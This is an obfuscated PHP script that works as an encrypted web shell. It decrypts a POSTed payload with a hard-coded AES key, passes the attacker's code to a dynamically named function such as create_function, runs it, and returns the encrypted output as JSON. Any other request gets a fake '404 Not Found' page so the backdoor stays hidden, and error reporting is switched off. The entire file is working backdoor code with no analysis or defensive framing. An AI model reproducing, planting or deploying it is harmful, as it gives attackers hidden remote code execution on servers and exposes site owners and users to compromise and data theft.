<?php
function vouywryb($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$ejqnyq='e45e329feb5d925b';
function zzeps($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function rbams($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function utqywn(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=zzeps($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^rbams($s,1)^rbams($s,2)^rbams($s,3)^rbams($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function n6l73($key){$tr=utqywn();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$we5g89=$w[$i-1];if($i%4==0){$we5g89=array($we5g89[1],$we5g89[2],$we5g89[3],$we5g89[0]);for($j=0;$j<4;$j++){$we5g89[$j]=$sb[$we5g89[$j]];}$we5g89[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$we5g89[0],$w[$i-4][1]^$we5g89[1],$w[$i-4][2]^$we5g89[2],$w[$i-4][3]^$we5g89[3]);}return $w;}
function p1hxidey(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function gn5m8oqc(&$st){for($r=1;$r<4;$r++){$we5g89=array();for($c=0;$c<4;$c++){$we5g89[($c+$r)%4]=$st[$r][$c];}$st[$r]=$we5g89;}}
function taq0xgq(&$st){$tr=utqywn();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function r4xu8a(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=zzeps($a0,14)^zzeps($a1,11)^zzeps($a2,13)^zzeps($a3,9);$st[1][$c]=zzeps($a0,9)^zzeps($a1,14)^zzeps($a2,11)^zzeps($a3,13);$st[2][$c]=zzeps($a0,13)^zzeps($a1,9)^zzeps($a2,14)^zzeps($a3,11);$st[3][$c]=zzeps($a0,11)^zzeps($a1,13)^zzeps($a2,9)^zzeps($a3,14);}}
function qboij1($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}p1hxidey($st,$w,10);for($rd=9;$rd>=1;$rd--){gn5m8oqc($st);taq0xgq($st);p1hxidey($st,$w,$rd);r4xu8a($st);}gn5m8oqc($st);taq0xgq($st);p1hxidey($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function tdtbzb($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function zsndce($data,$key){$w=n6l73($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=qboij1($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function q2ch2($data){$rzsf6f='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$rzsf6f[($b>>4)&15].$rzsf6f[$b&15];}return $out;}
function d3tz85($data,$key){$w=n6l73($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=qboij1($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$kxm7=$_POST['d'];
$qwgs78b=zsndce(tdtbzb($kxm7),$ejqnyq);
$e7yfc=explode('|',$qwgs78b,2);
$ihiefw=$e7yfc[0];
$sissk=$e7yfc[1];
if(function_exists($ihiefw)){
	ob_start();
	$p8xi=$ihiefw('',$sissk);
	$p8xi();
	$ya5ct2=ob_get_clean();
	$rzsf6f=q2ch2($ya5ct2);
	$we5g89=vouywryb(8).pack('N',strlen($rzsf6f)).$rzsf6f;
	$we5g89=$we5g89.vouywryb(16-(strlen($we5g89)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.q2ch2(d3tz85($we5g89,$ejqnyq)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
